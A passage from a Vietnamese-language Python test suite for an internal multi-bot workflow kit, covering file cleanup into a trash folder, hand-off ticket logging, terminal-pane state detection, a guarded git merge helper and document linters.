            self.assertEqual((kq[0].ma, kq[0].bot), ("brief-prd", "vision"), cau)

    def test_skill_vision_va_khuon(self):
        skill = self.doc("bots/vision/skills/vision-viet-brief/SKILL.md")
        self.assertIn("## Brief theo luồng", skill)
        for cum in ("thu_muc.kho_ban_giao", "review ok", "man-hinh.md", "PROMPT-PRISM.md", "<user>", "Một commit, một tag"):
            self.assertIn(cum, skill)
        self.assertIn("mau-man-trong-prototype.md", skill)
        khuon = self.doc("bots/vision/skills/vision-viet-brief/mau-man-trong-prototype.md")
        for cum in ("## Màn trong prototype", "design_handoff", "#### Chỗ brief khác prototype",
                    "#### Có trong prototype nhưng không làm", "Đường dẫn trên máy PRISM", "Đường dẫn trong kho"):
            self.assertIn(cum, khuon)

    def test_jarvis(self):
        skill = self.doc("bots/jarvis/skills/jarvis-dieu-phoi/SKILL.md")
        self.assertIn("## Brief theo luồng cho PRISM ở máy khác", skill)
        self.assertIn("mau-prompt-prism.md", skill)
        khuon = self.doc("bots/jarvis/skills/jarvis-dieu-phoi/mau-prompt-prism.md")
        self.assertIn("tính từ thư mục dự án của kho", khuon)
        self.assertIn("không làm lại phase design", khuon)
        self.assertIn("1c.", self.doc("bots/jarvis/skills/jarvis-nhan-viec/SKILL.md"))
        claude = self.doc("bots/jarvis/CLAUDE.md")
        self.assertIn("PROMPT-PRISM.md", claude)
        self.assertIn("Brief theo luồng", claude)
        self.assertIn("thu_muc.kho_ban_giao", self.doc("bots/vision/CLAUDE.md"))

    def test_khuon_khong_lo_du_lieu_du_an(self):
        # đường dẫn máy trong khuôn chỉ được dùng ký hiệu <user>, không có đường dẫn có tên tài khoản
        for r in ("bots/vision/skills/vision-viet-brief/mau-man-trong-prototype.md",
                  "bots/jarvis/skills/jarvis-dieu-phoi/mau-prompt-prism.md"):
            self.assertIsNone(re.search(r"(?i)[A-Z]:\\\\?Users\\\\?(?!<user>)\w|/Users/\w", self.doc(r)), r)

    def test_ho_so_mau_va_kiem(self):
        hs = cai_dat.doc_ho_so(GOC / "profiles/_mau/ho-so-du-an.yaml")
        self.assertEqual(cai_dat.lay(hs, "thu_muc.kho_ban_giao", None), "")
        self.assertEqual(cai_dat.lay(hs, "thu_muc.ban_giao_may_prism", None), "")
        # hồ sơ cắt của Vision và Jarvis có hai trường; Friday (Gemini) thì không
        hs["thu_muc"]["kho_ban_giao"] = "/tmp/kho/du-an"
        self.assertEqual(cai_dat.cat_ho_so(hs, "vision")["thu_muc"]["kho_ban_giao"], "/tmp/kho/du-an")
        self.assertIn("kho_ban_giao", cai_dat.cat_ho_so(hs, "jarvis")["thu_muc"])
        self.assertNotIn("kho_ban_giao", cai_dat.cat_ho_so(hs, "friday")["thu_muc"])
        self.assertIn('lay(hs, "thu_muc.kho_ban_giao")', self.doc("kit/cai_dat.py"))


def time_now() -> float:
    import time
    return time.time()


don_rac = nap("don_rac", GOC / "kit/don_rac.py")


class TestKit114DonRac(unittest.TestCase):
    """Kit 1.14 (anh chốt 16/12/2026): dọn ảnh, log, phiếu 7 ngày sau khi việc đóng, chỉ chuyển vào thùng rác."""

    def setUp(self):
        self.tam = Path(tempfile.mkdtemp()).resolve()   # kit 1.15.1: macOS, /tmp là liên kết tới /private/tmp; don_rac trả đường dẫn đã resolve
        self.addCleanup(shutil.rmtree, self.tam)
        self.p0 = self.tam / "p0"
        self.bg = self.p0 / "_ban-giao"
        self.proto = self.tam / "proto"
        self.bai_hoc = self.tam / "x-bai-hoc"
        for d in (self.bg, self.proto, self.bai_hoc / "so-tuan"):
            d.mkdir(parents=True)
        (self.p0 / "anh-goc.png").write_bytes(b"png")            # Phase 0: không bao giờ đụng
        self.hs = self.tam / "hs.yaml"
        self.viet_ho_so(self.proto)
        self.cu = time.time() - 40 * 86400

    def viet_ho_so(self, proto: Path):
        self.hs.write_text(f"du_an: x\nten_hien_thi: X\nthu_muc:\n  phase0: {self.p0.as_posix()}\n"
                           f"prototype:\n  thu_muc: {proto.as_posix()}\n", encoding="utf-8")

    def ghi(self, p: Path, noi: str = "x", cu: bool = True):
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(noi, encoding="utf-8")
        if cu:
            os.utime(p, (self.cu, self.cu))
        return p

    def so_tuan(self):
        y, w, _ = date.today().isocalendar()
        self.ghi(self.bai_hoc / "so-tuan" / f"{y}-W{w:02d}.md", cu=False)

    def viec_dong(self):
        v = self.bg / "2026-11-20-dang-nhap"
        self.ghi(v / "TRANG-THAI.md", "| Giai đoạn | ket-thuc |\n")
        self.ghi(v / "NHAT-KY-BAN-GIAO.md")
        self.ghi(v / "01-vision-den-bot-prism.md", "---\nphieu: 01\ntu: vision\nden: bot-prism\nloai: import\n---\n")
        self.ghi(v / "02-vision-den-dum-e.md", "---\nviec: 2026-11-20-dang-nhap\nprototype: dn\ntu: vision\nden: dum-e\n---\n")
        self.ghi(v / "kiem" / "validate-lan-1.txt")
        self.ghi(v / "anh" / "man-1440.png")
        return v

    def test_phien_ban(self):
        self.assertIn("## 1.14", (GOC / "CHANGELOG.md").read_text(encoding="utf-8"))

    def test_cho_so_tuan_roi_moi_don(self):
        self.viec_dong()
        rc, ra = im_lang(don_rac.main, ["--ho-so", str(self.hs)])
        self.assertEqual(rc, 0)
        self.assertIn("0 việc", ra)
        self.assertIn("chờ sổ tuần", ra)
        rc, ra = im_lang(don_rac.main, ["--ho-so", str(self.hs), "--khong-cho-so-tuan"])
        self.assertIn("1 việc, 3 file", ra)

    def test_chay_thu_khong_chuyen_gi(self):
        v = self.viec_dong()
        self.so_tuan()
        rc, ra = im_lang(don_rac.main, ["--ho-so", str(self.hs)])
        self.assertIn("CHẠY THỬ", ra)
        self.assertIn("1 việc, 3 file", ra)                                # phiếu 01, kiem/*.txt, ảnh
        self.assertTrue((v / "anh" / "man-1440.png").exists())

    def test_that_chuyen_vao_thung_va_khoi_phuc(self):
        v = self.viec_dong()
        self.so_tuan()
        rc, ra = im_lang(don_rac.main, ["--ho-so", str(self.hs), "--that"])
        self.assertEqual(rc, 0)
        hom_nay = datetime.now().strftime("%Y-%m-%d")
        thung = self.bg / "_thung-rac" / hom_nay / v.name
        self.assertTrue((thung / "anh" / "man-1440.png").exists())
        self.assertTrue((thung / "01-vision-den-bot-prism.md").exists())
        self.assertFalse((v / "anh").exists())                             # thư mục rỗng được gỡ
        for giu in ("TRANG-THAI.md", "NHAT-KY-BAN-GIAO.md", "02-vision-den-dum-e.md"):   # hợp đồng dựng giữ
            self.assertTrue((v / giu).exists(), giu)
        self.assertIn(v.name, (self.bg / "_thung-rac" / "NHAT-KY-DON.md").read_text(encoding="utf-8"))
        self.assertTrue((self.p0 / "anh-goc.png").exists())
        self.assertIn("Thùng rác anh xoá tay", ra)
        rc, _ = im_lang(don_rac.main, ["--ho-so", str(self.hs), "--khoi-phuc", hom_nay])
        self.assertTrue((v / "anh" / "man-1440.png").exists())

    def test_viec_mo_hay_moi_dong_khong_don(self):
        mo = self.bg / "2026-11-01-mo"
        self.ghi(mo / "TRANG-THAI.md", "| Giai đoạn | validate |\n")
        self.ghi(mo / "anh" / "a.png")
        moi = self.bg / "2026-12-14-moi"
        self.ghi(moi / "TRANG-THAI.md", "| Giai đoạn | ket-thuc |\n", cu=False)
        self.ghi(moi / "anh" / "a.png", cu=False)
        self.so_tuan()
        rc, ra = im_lang(don_rac.main, ["--ho-so", str(self.hs), "--ngay", "7"])
        self.assertIn("0 việc", ra)
        self.assertIn("Im 40 ngày mà chưa có dấu đóng", ra)

    def test_ban_cu_cua_nguyen_mau_va_file_git(self):
        self.so_tuan()
        for viec in ("2026-11-20-dn-v1", "2026-12-01-dn-v2"):
            self.ghi(self.bg / viec / "hop-dong.md", f"---\nviec: {viec}\nprototype: dn\ntu: vision\nden: dum-e\n---\n")
        cu = self.proto / "2026-11-20-dn-v1"
        self.ghi(cu / "dn_v1.html")
        self.ghi(cu / "dn_v1_goc.html")
        self.ghi(cu / "dn_v1.html_truoc_1030")
        self.ghi(cu / "kiem" / "nt_a.py")
        self.ghi(cu / "kiem" / "out" / "nt_a_1440.txt")
        self.ghi(cu / "kiem" / "out" / "tom-tat.md")
        self.ghi(cu / "anh" / "s.png")
        moi = self.proto / "2026-12-01-dn-v2"
        self.ghi(moi / "anh" / "s.png")
        du, _, _ = don_rac.quet(cai_dat.doc_ho_so(self.hs), 7)
        rac = {p.relative_to(self.proto).as_posix() for v in du for p in v.rac}
        self.assertEqual(rac, {"2026-11-20-dn-v1/dn_v1_goc.html", "2026-11-20-dn-v1/dn_v1.html_truoc_1030",
                               "2026-11-20-dn-v1/kiem/out/nt_a_1440.txt", "2026-11-20-dn-v1/anh/s.png"})
        # file git đang theo dõi thì giữ
        g = ["git", "-C", str(cu), "-c", "user.email=a@example.com", "-c", "user.name=a"]
        subprocess.run(["git", "init", "-q", str(cu)], check=True)
        subprocess.run(g + ["add", "anh/s.png"], check=True)
        subprocess.run(g + ["commit", "-qm", "x"], check=True)
        du, _, _ = don_rac.quet(cai_dat.doc_ho_so(self.hs), 7)
        rac = {p.name for v in du for p in v.rac}
        self.assertNotIn("s.png", rac)

    def test_goc_chua_vung_cam_thi_bo_qua(self):
        self.viet_ho_so(self.tam)                                          # prototype trỏ lên thư mục chứa Phase 0
        self.so_tuan()
        self.viec_dong()
        rc, ra = im_lang(don_rac.main, ["--ho-so", str(self.hs)])
        self.assertIn(f"bỏ qua {self.tam.resolve()}", ra)

    def test_luat_va_skill_karen(self):
        doc_ = lambda r: (GOC / r).read_text(encoding="utf-8")
        self.assertIn("don_rac.py", doc_("guidelines/luat-chung.md"))
        self.assertIn("25.", doc_("guidelines/luat-chung.md"))
        self.assertIn("don_rac.py", doc_("bots/karen-giu-so/skills/karen-so-tuan/SKILL.md"))
        self.assertIn("trừ luật 25", doc_("skills/ban-giao-bot/SKILL.md"))
        self.assertIn("don_rac:", doc_("profiles/_mau/ho-so-du-an.yaml"))


viec_kit = nap("viec", GOC / "kit/viec.py")
so_giao_nhan = nap("so_giao_nhan", GOC / "kit/so_giao_nhan.py")
man_hinh = nap("man_hinh", GOC / "kit/man_hinh.py")
gop_nhanh = nap("gop_nhanh", GOC / "kit/gop_nhanh.py")
loc_finding = nap("loc_finding", GOC / "bots/bot-prism/skills/bot-prism-van-hanh/scripts/loc_finding.py")

MAN_HOI_QUYEN = "Bash command\n  git -C /x log\nDo you want to proceed?\n❯ 1. Yes\n  2. No"


class TestKit116Retro(unittest.TestCase):
    """Kit 1.16: 12 vấn đề của retro 24/12/2026."""

    def setUp(self):
        self.tam = Path(tempfile.mkdtemp()).resolve()
        self.addCleanup(shutil.rmtree, self.tam)
        self.p0, self.bg, self.jv, self.bh = (self.tam / x for x in ("p0", "bg", "jarvis", "bai-hoc"))
        for p in (self.p0, self.bg, self.jv, self.bh):
            p.mkdir()
        self.f_hs = self.tam / "hs.yaml"
        self.f_hs.write_text(
            f"du_an: x\nten_hien_thi: X\norca_bot: [jarvis]\nbot_bat:\n  jarvis: true\n  karen: true\nthu_muc:\n"
            f"  phase0: {self.p0.as_posix()}\n  ban_giao: {self.bg.as_posix()}\n  jarvis: {self.jv.as_posix()}\n"
            f"  bai_hoc: {self.bh.as_posix()}\n", encoding="utf-8")
        self.hs = cai_dat.doc_ho_so(self.f_hs)
        self.viec = self.jv / "viec" / "2026-12-20-a"
        self.viec.mkdir(parents=True)
        self.kh = self.viec / "KE-HOACH.md"
        self.kh.write_text("---\nviec: 2026-12-20-a\nchat_dieu_phoi: chat-7\n---\n# Kế hoạch\n\n## Xong khi\n- [ ] file x · bằng chứng:\n",
                           encoding="utf-8")

    def phieu(self, ten: str, fm: str, cu_phut: int = 60) -> Path:
        p = self.viec / ten
        p.write_text(f"---\n{fm}\n---\nthân", encoding="utf-8")
        t = time.time() - cu_phut * 60
        os.utime(p, (t, t))
        return p

    def orca_gia(self, than: str) -> None:
        """Orca giả: script Python đọc tham số; ghi lại lệnh vào goi.txt."""
        f = self.tam / "orca-gia"
        f.write_text(f"#!{sys.executable}\nimport sys, json\na = sys.argv[1:]\n"
                     f"open({str(self.tam / 'goi.txt')!r}, 'a').write(json.dumps(a, ensure_ascii=False) + '\\n')\n{than}\n",
                     encoding="utf-8")
        f.chmod(0o755)
        cu = os.environ.get("ORCA_CLI_COMMAND")
        os.environ["ORCA_CLI_COMMAND"] = str(f)
        self.addCleanup(lambda: os.environ.pop("ORCA_CLI_COMMAND", None) if cu is None
                        else os.environ.__setitem__("ORCA_CLI_COMMAND", cu))

    def da_goi(self) -> list[list[str]]:
        f = self.tam / "goi.txt"
        return [json.loads(d) for d in f.read_text(encoding="utf-8").splitlines()] if f.is_file() else []

    # ---- 1: kiểm treo, đóng việc
    def test_phieu_co_loi_dap_trong_so_thi_khong_treo(self):
        p = self.phieu("01-jarvis-den-vision.md", "phieu: 01\ntu: jarvis\nden: vision")
        self.assertEqual(len(kiem_treo.phieu_treo([self.viec], 20)), 1)
        luc = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        gui = {"luc": luc, "phieu": p.as_posix(), "tin": "m1", "tu": "jarvis", "viec": self.viec.name}
        self.assertEqual(len(kiem_treo.phieu_treo([self.viec], 20, so_gn=[gui])), 1)          # mới có tin giao
        self.assertEqual(kiem_treo.phieu_treo([self.viec], 20, so_gn=[gui, {"luc": luc, "tra_loi_tin": "m1"}]), [])
        khac = {"luc": luc, "tu": "vision", "viec": self.viec.name, "tra_loi_phieu": "9"}
        self.assertEqual(len(kiem_treo.phieu_treo([self.viec], 20, so_gn=[gui, khac])), 1)     # đáp phiếu khác

    def test_viec_dong_nhan_nhieu_cach_ghi(self):
        for chu, dong in (("đóng lúc 2026-12-20 10:00", True), ("ĐÃ ĐÓNG 20/12", True),
                          ("## Xong khi\n- [x] a · bằng chứng: b\n", True), ("## Xong khi\n- [x] a\n- [ ] b\n", False),
                          ("xong thì ghi đóng lúc <giờ>", False)):
            self.assertEqual(bool(viec_kit.ke_hoach_dong(chu)), dong, chu)

    def test_dong_viec_mot_lenh(self):
        so = self.jv / "CAU-HOI-MO.json"
        im_lang(so_cau_hoi.main, ["--so", str(so), "mo", "--bot", "vision", "--cau", "hỏi", "--phieu",
                                  str(self.viec / "01-vision-den-jarvis.md")])
        (self.jv / "TRANG-THAI.md").write_text("# TT\n| 2026-12-20-a | đang làm |\n| viec-khac | b |\n", encoding="utf-8")
        ma, ra = im_lang(kiem_treo.main, ["dong", str(self.kh), "--ho-so", str(self.f_hs)])
        self.assertEqual(ma, 1)
        self.assertIn("C1", ra)
        self.assertNotIn("đóng lúc", self.kh.read_text(encoding="utf-8"))
        ma, ra = im_lang(kiem_treo.main, ["dong", str(self.kh), "--ho-so", str(self.f_hs), "--huy", "anh bỏ việc này"])
        self.assertEqual(ma, 0, ra)
        self.assertTrue(viec_kit.ke_hoach_dong(self.kh.read_text(encoding="utf-8")))
        self.assertEqual(so_cau_hoi.dang_mo(so_cau_hoi.doc(so)), [])
        self.assertNotIn("2026-12-20-a", (self.jv / "TRANG-THAI.md").read_text(encoding="utf-8"))
        self.assertIn("viec-khac", (self.jv / "TRANG-THAI.md").read_text(encoding="utf-8"))
        self.assertTrue(list((self.jv / "_cu").glob("TRANG-THAI_*.md")))

    def test_chi_danh_thuc_khi_co_cho_treo_moi(self):
        t = time.time()
        x = kiem_treo.Treo("phiếu 1", "phieu:1", t - 3600, "v")
        self.assertEqual(kiem_treo.so_luot_truoc(self.hs, [x], t), [x])
        self.assertEqual(kiem_treo.so_luot_truoc(self.hs, [x], t + 3600), [])                 # đã báo, chưa quá 4 giờ
        self.assertEqual(kiem_treo.so_luot_truoc(self.hs, [x], t + 5 * 3600), [x])
        kiem_treo.so_luot_truoc(self.hs, [], t + 5 * 3600)                                    # hết treo: ghi số đo
        sk = [json.loads(d) for d in (self.bh / "su-kien.jsonl").read_text(encoding="utf-8").splitlines()]
        self.assertEqual([(s["chi_so"], s["gia_tri"], s["viec"]) for s in sk], [("treo-phut", 360, "v")])

    # ---- 4: màn hình pane
    def test_nhan_trang_thai_man(self):
        self.assertEqual(man_hinh.xep(MAN_HOI_QUYEN), "cho-quyen")
        self.assertEqual(man_hinh.xep("Select login method:\n 1. Claude account"), "dang-nhap")
        self.assertEqual(man_hinh.xep("5-hour limit reached ∙ resets 3pm"), "het-han-muc")
        self.assertEqual(man_hinh.xep(MAN_HOI_QUYEN + "\n" + "\n".join(f"dòng {i}" for i in range(30))), "")  # chữ cũ
        nay = datetime(2026, 12, 24, 16, 0)
        self.assertEqual(man_hinh.gio_mo_lai("resets 3pm", nay), datetime(2026, 12, 25, 15, 0))
        self.assertEqual(man_hinh.gio_mo_lai("resets 6:30pm", nay), datetime(2026, 12, 24, 18, 30))
        self.assertEqual(man_hinh.gio_mo_lai("resets Jan 2 at 9am", nay), datetime(2027, 1, 2, 9, 0))
        self.assertIsNone(man_hinh.gio_mo_lai("limit reached", nay))

    def gui(self, *ts: str) -> tuple[int, str]:
        import contextlib
        loi = io.StringIO()
        with contextlib.redirect_stderr(loi):
            ma, ra = im_lang(orca_gui.main, ["orchestration", "send", *ts])
        return ma, ra + loi.getvalue()

    @unittest.skipIf(sys.platform.startswith("win"), "Orca giả là script có shebang")
    def test_khong_gui_vao_pane_hong(self):
        self.orca_gia("print(json.dumps({'text': '5-hour limit reached ∙ resets 3pm'})) if a[0] == 'terminal' else print('{}')")
        ma, ra = self.gui("--to", "term_1", "--subject", "x")
        self.assertEqual(ma, 3)
        self.assertIn("Hẹn gửi lại", ra)
        self.assertFalse([g for g in self.da_goi() if g[0] == "orchestration"])
        self.assertEqual(self.gui("--to", "term_1", "--subject", "x", "--bo-kiem-man")[0], 0)
        self.assertNotIn("--bo-kiem-man", self.da_goi()[-1])
        self.orca_gia("print('terminal_handle_stale'); sys.exit(1)")
        ma, ra = self.gui("--to", "term_1", "--subject", "x")
        self.assertEqual(ma, 3)
        self.assertIn("mo_phien.py", ra)

    # ---- 5: đúng chat, một phiên
    @unittest.skipIf(sys.platform.startswith("win"), "Orca giả là script có shebang")
    def test_phieu_tra_tu_dien_chat(self):
        self.orca_gia("print(json.dumps({'messageId': 'm9'}))")
        self.phieu("01-jarvis-den-vision.md", "phieu: 01\ntu: jarvis\nden: vision\ntra_cho: bot:Jarvis --chat chat-3")
        tra = self.phieu("02-vision-den-jarvis.md", "phieu: 02\ntu: vision\nden: jarvis\ntra_loi_phieu: 01")
        self.assertEqual(self.gui("--to", "bot:Jarvis", "--subject", "x", "--body", f"xong {tra}")[0], 0)
        g = self.da_goi()[-1]
        self.assertEqual(g[g.index("--chat") + 1], "chat-3")
        # dán nguyên tra_cho vào --to thì tách thành hai cờ
        self.gui("--to", "bot:Jarvis --chat chat-3", "--subject", "x")
        g = self.da_goi()[-1]
        self.assertEqual((g[g.index("--to") + 1], g[g.index("--chat") + 1]), ("bot:Jarvis", "chat-3"))
        # Jarvis giao mà quên tra_cho: từ chối
        thieu = self.phieu("03-jarvis-den-karen.md", "phieu: 03\ntu: jarvis\nden: karen")
        n = len(self.da_goi())
        self.assertEqual(self.gui("--to", "bot:Karen", "--subject", "x", "--body", str(thieu))[0], 2)
        self.assertEqual(len(self.da_goi()), n)

    def test_so_giao_nhan_ghi_theo_du_an(self):
        cai_dat.phien_ban.ghi_da_cai(self.tam, "x", ban_giao=self.bg.as_posix(), thu_muc_bot={"vision": self.p0.as_posix()})
        p = self.phieu("01-jarvis-den-vision.md", "phieu: 01\ntu: jarvis\nden: vision")
        x = so_giao_nhan.ghi(["orchestration", "send", "--to", "t1", "--body-file", str(p)], '{"messageId": "m1"}', self.p0, self.tam)
        self.assertEqual((x["tu"], x["bot_nhan"], x["tin"], x["so_phieu"]), ("jarvis", "vision", "m1", "1"))
        y = so_giao_nhan.ghi(["orchestration", "reply", "--id", "m1", "--body", "xong"], "", self.p0, self.tam)
        self.assertEqual((y["tu"], y["tra_loi_tin"]), ("vision", "m1"))
        self.assertTrue(so_giao_nhan.da_tra(so_giao_nhan.doc_so(self.bg), p.resolve(), "1", "vision", 0))
        self.assertIsNone(so_giao_nhan.ghi(["orchestration", "send"], "", Path("/"), self.tam))   # ngoài dự án

    def test_so_phieu_khong_trung(self):
        self.phieu("01-jarvis-den-vision.md", "phieu: 01")
        ten = [im_lang(orca_gui.main, ["so-phieu", str(self.viec), "--tu", "vision", "--den", "dum_e"])[1].strip()
               for _ in range(2)]
        self.assertEqual([Path(t).name for t in ten], ["02-vision-den-dum-e.md", "03-vision-den-dum-e.md"])

    def test_khoa_mo_phien(self):
        self.assertEqual(mo_phien.lay_khoa(self.hs, "vision", "PRD E3"), 0)
        self.assertGreaterEqual(mo_phien.lay_khoa(self.hs, "vision", "prd  e3"), 1)
        self.assertEqual(mo_phien.lay_khoa(self.hs, "vision", "PRD E4"), 0)
        f = mo_phien.file_khoa(self.hs, "vision", "PRD E3")
        cu = time.time() - 700
        os.utime(f, (cu, cu))
        self.assertEqual(mo_phien.lay_khoa(self.hs, "vision", "PRD E3"), 0)

    # ---- 2: bài học
    def test_luu_y_doc_khuon_that(self):
        noi = ("- 22/12 (v45): Bấm mọi dòng trước khi báo xong.\n- 21/12: Đã cũ (ĐÃ THÀNH LUẬT: skill x)\n\n"
               "| Ngày | Sự cố | Số lần |\n|---|---|---|\n| 20/12/2026 | rớt mạng | 3 |\n\n"
               "| Ngày | Tình huống | Bài học | Đã thành luật ở đâu |\n|---|---|---|---|\n"
               "| 19/12/2026 | a | Đo canh hàng. | đề xuất, chờ anh duyệt |\n| 18/12/2026 | a | Bài đã xong. | skill dume |\n")
        self.assertEqual([x[1] for x in luu_y.doc_luu_y(noi)], ["Bấm mọi dòng trước khi báo xong", "Đo canh hàng"])
        self.assertEqual(luu_y.soat(noi), [])
        self.assertEqual(len(luu_y.soat("- 22/12 quên dấu hai chấm\n")), 1)
        moi, loi = luu_y.danh_dau(noi, "Đo canh hàng", "luật 9")
        self.assertEqual(loi, "")
        self.assertEqual([x[1] for x in luu_y.doc_luu_y(moi)], ["Bấm mọi dòng trước khi báo xong"])
        self.assertTrue(luu_y.danh_dau(noi, "không có", "x")[1])

    # ---- 3: hook trả lệnh ghép
    def test_hook_tra_lenh_ghep(self):
        for lenh, tra in (("cd /x && git log", True), ('F=/a; cat "$F"', True), ("echo $(date)", True), ("git -C /x log", False),
                          ("git status && git log", False), ("echo 'giá $(x)'", False), ("cat <<E\nA=1\nE", False),
                          ("cd /x", False), ('git commit -m "a; b"', False)):
            self.assertEqual(bool(hook_quyen.lenh_ghep(lenh)), tra, lenh)
        for che_do, co in (("danh_sach", True), ("sandbox", False)):
            f = self.tam / f"{che_do}.json"
            cai_dat.ghi_quyen({**self.hs, "quyen": {"che_do": che_do}}, self.f_hs, self.tam, f, True, "vision")
            self.assertEqual("--tra-lenh-ghep" in f.read_text(encoding="utf-8"), co, che_do)

    # ---- 6: kiểm prototype
    def test_kiem_chay_dung_ban(self):
        kiem = self.p0 / "kiem"
        kiem.mkdir()
        html = self.p0 / "2026-12-22_dang-nhap_v3.html"
        html.write_text("<script>let a = 1;</script>Tên cũ", encoding="utf-8")
        ca = kiem / "a.py"
        ca.write_text("# kiem: tang=smoke; nhan=bat-buoc\nimport os; print(os.environ['KIEM_FILE'])\n", encoding="utf-8")
        goc = [str(kiem), "--ho-so", str(self.f_hs), "--day-du"]
        self.assertEqual(im_lang(kiem_chay.main, goc)[0], 2)                                    # thiếu --file
        ma, ra = im_lang(kiem_chay.main, [*goc, "--file", str(html)])
        self.assertEqual(ma, 0, ra)
        self.assertIn("md5", (kiem / "out" / "tom-tat.md").read_text(encoding="utf-8"))
        self.assertEqual(im_lang(kiem_chay.main, [*goc, "--file", str(html), "--tu-cu", "tên cũ"])[0], 2)
        ca.write_text("# kiem: tang=smoke; nhan=bat-buoc\nF = '2026-12-20_dang-nhap_v2.html'\n", encoding="utf-8")
        ma, ra = im_lang(kiem_chay.main, [*goc, "--file", str(html)])
        self.assertEqual(ma, 2)
        self.assertIn("_v2.html", ra)
        ca.write_text("# kiem: tang=smoke; nhan=chung\nprint(1)\n", encoding="utf-8")
        self.assertIn("bộ ca bắt buộc", im_lang(kiem_chay.main, [*goc, "--file", str(html)])[1])
        if shutil.which("node"):
            html.write_text("<script>let a = ;</script>", encoding="utf-8")
            self.assertIn("SyntaxError", im_lang(kiem_chay.main, [*goc, "--file", str(html)])[1])

    def test_ca_bat_buoc_duoc_nhan(self):
        nguon = GOC / "bots/dum-e-prototype-builder/skills/dume-tu-nghiem-thu/scripts/ca_bat_buoc.py"
        ca, _ = kiem_chay.tim_ca(nguon.parent)
        self.assertIn("bat-buoc", next(c for c in ca if c.file.name == nguon.name).nhan)

    # ---- 7: brief, finding
    def brief(self, than: str) -> dict:
        f = self.tam / "b.md"
        f.write_text(than, encoding="utf-8")
        return {k.ma: k for k in kiem_brief.chay(kiem_brief.doc_brief(f), None, "nhap", ["Tên cũ"])}

    def test_brief_k05_k13_den_k16(self):
        goc = "## 5. Phạm vi\n- US-012 Must: đăng nhập{}\n## 10. Kịch bản\nHappy: bấm {}\n## 15. Mở\n### 15.3 Câu hỏi\n- US-012 chặn sprint\n"
        kq = self.brief(goc.format("", "xuất JSON") + "PRD-E2, tên cũ, xem §9.2\n")
        self.assertEqual([kq[m].trang_thai for m in ("K05", "K13", "K14", "K15", "K16")], ["LỖI", "LỖI", "CẦN XÉT", "CẦN XÉT", "LỖI"])
        kq = self.brief(goc.format(" (Chưa sẵn sàng)", 'nút "Tải JSON"') + "xem §15.3, §10 của file kia\n")
        self.assertEqual([kq[m].trang_thai for m in ("K05", "K13", "K14", "K15", "K16")], ["ĐẠT"] * 5)

    def test_goi_g8_g9_g10(self):
        noi = ("## 10. Kịch bản\n| # | Nhãn | Điều kiện | Hành động | Kết quả |\n|---|---|---|---|---|\n"
               "| 10.1.1 | Happy | có tài khoản hoặc khách | bấm nút | vào |\n## 12. Khác\nxem 10.1.7 và tên cũ\n")
        kq = {k.ma: k.trang_thai for k in kiem_goi.kiem(noi, "", ["tên cũ"])}
        self.assertEqual((kq["G8"], kq["G9"], kq["G10"]), ("CẢNH BÁO", "LỖI", "LỖI"))

    def test_loc_finding(self):
        nay, truoc = self.tam / "n.md", self.tam / "t.md"
        nay.write_text("## Blocker\n- SEM-1: a\n- SEM-1: b\n## Warning\n- PROD-5: c\n", encoding="utf-8")
        truoc.write_text("- [blocker] SEM-1: cũ\n", encoding="utf-8")
        ma, ra = im_lang(loc_finding.main, [str(nay), "--truoc", str(truoc)])
        self.assertEqual(ma, 0)
        self.assertIn("| SEM-1 | 2 | 1 |", ra)
        self.assertIn("cả hai vòng: SEM-1.", ra)
        self.assertNotIn("SEM-1:", im_lang(loc_finding.main, [str(nay), "--muc", "warn"])[1])
        self.assertEqual(im_lang(loc_finding.main, [str(nay), "--luat", "XS"])[0], 1)

    # ---- 11: gộp nhánh
    def test_gop_nhanh_co_rao(self):
        kho = self.tam / "kho"
        kho.mkdir()
        git(kho, "init", "-q", "-b", "main")
        for k, v in (("user.name", "t"), ("user.email", "t@example.com"), ("commit.gpgsign", "false")):
            git(kho, "config", k, v)

        def luu(ten, chu, tin):
            (kho / ten).write_text(chu, encoding="utf-8")
            git(kho, "add", ten)
            git(kho, "commit", "-q", "-m", tin)
        luu("a.txt", "1\n", "goc")
        git(kho, "switch", "-q", "-c", "sprint/v5")
        git(kho, "switch", "-q", "-c", "docs/x")
        luu("b.txt", "2\n", "them b")
        lenh = lambda vao, *th: im_lang(gop_nhanh.main, ["--ho-so", str(self.f_hs), "--kho", str(kho), "--tu", "docs/x",
                                                         "--vao", vao, "--loi-anh", "gộp docs/x đi, 10:00", *th])
        self.assertEqual(lenh("sprint/v5", "--that")[0], 2)                                    # mặc định tắt
        self.f_hs.write_text(self.f_hs.read_text(encoding="utf-8") + f"quyen_vision:\n  merge: ['{kho.as_posix()}']\n", encoding="utf-8")
        self.assertEqual(lenh("main", "--that")[0], 2)
        dau = git(kho, "rev-parse", "sprint/v5")
        self.assertEqual(lenh("sprint/v5")[0], 0)
        self.assertEqual(git(kho, "rev-parse", "sprint/v5"), dau)                              # xem trước không đổi gì
        self.assertEqual(lenh("sprint/v5", "--that")[0], 0)
        self.assertIn("gộp docs/x đi", git(kho, "log", "-1", "--format=%B", "sprint/v5"))
        luu("a.txt", "sprint\n", "sua a")
        git(kho, "switch", "-q", "docs/x")
        luu("a.txt", "docs\n", "sua a khac")
        dau = git(kho, "rev-parse", "sprint/v5")
        ma, ra = lenh("sprint/v5", "--that")
        self.assertEqual(ma, 1)
        self.assertIn("a.txt", ra)
        self.assertEqual((git(kho, "rev-parse", "sprint/v5"), git(kho, "status", "--porcelain"),
                          git(kho, "rev-parse", "--abbrev-ref", "HEAD")), (dau, "", "docs/x"))

    def test_quyen_gop_chi_khi_ho_so_bat(self):
        self.assertIn("Không được merge", cai_dat.mo_ta_quyen_vision(self.hs))
        hs = {**self.hs, "quyen_vision": {"merge": [self.p0.as_posix()]}}
        self.assertIn("gop_nhanh.py", cai_dat.mo_ta_quyen_vision(hs))
        for x, bot, co in ((hs, "vision", True), (self.hs, "vision", False), (hs, "jarvis", False)):
            f = self.tam / f"q-{bot}-{co}.json"
            cai_dat.ghi_quyen(x, self.f_hs, self.tam, f, True, bot)
            self.assertEqual("gop_nhanh.py" in f.read_text(encoding="utf-8"), co)

    # ---- 10, 12: số đo, lỗi nhỏ
    def test_su_kien_khong_ghi_trung(self):
        lenh = lambda bot, cau: im_lang(ghi_su_kien.main, ["--bai-hoc", str(self.bh), "--bot", bot, "--viec", "a", "cong", "--cong",
                                                           "chot-brief", "--ket-qua", "duyet-ngay", "--cau-anh", cau])
        lenh("vision", "Ok, chốt nhé")
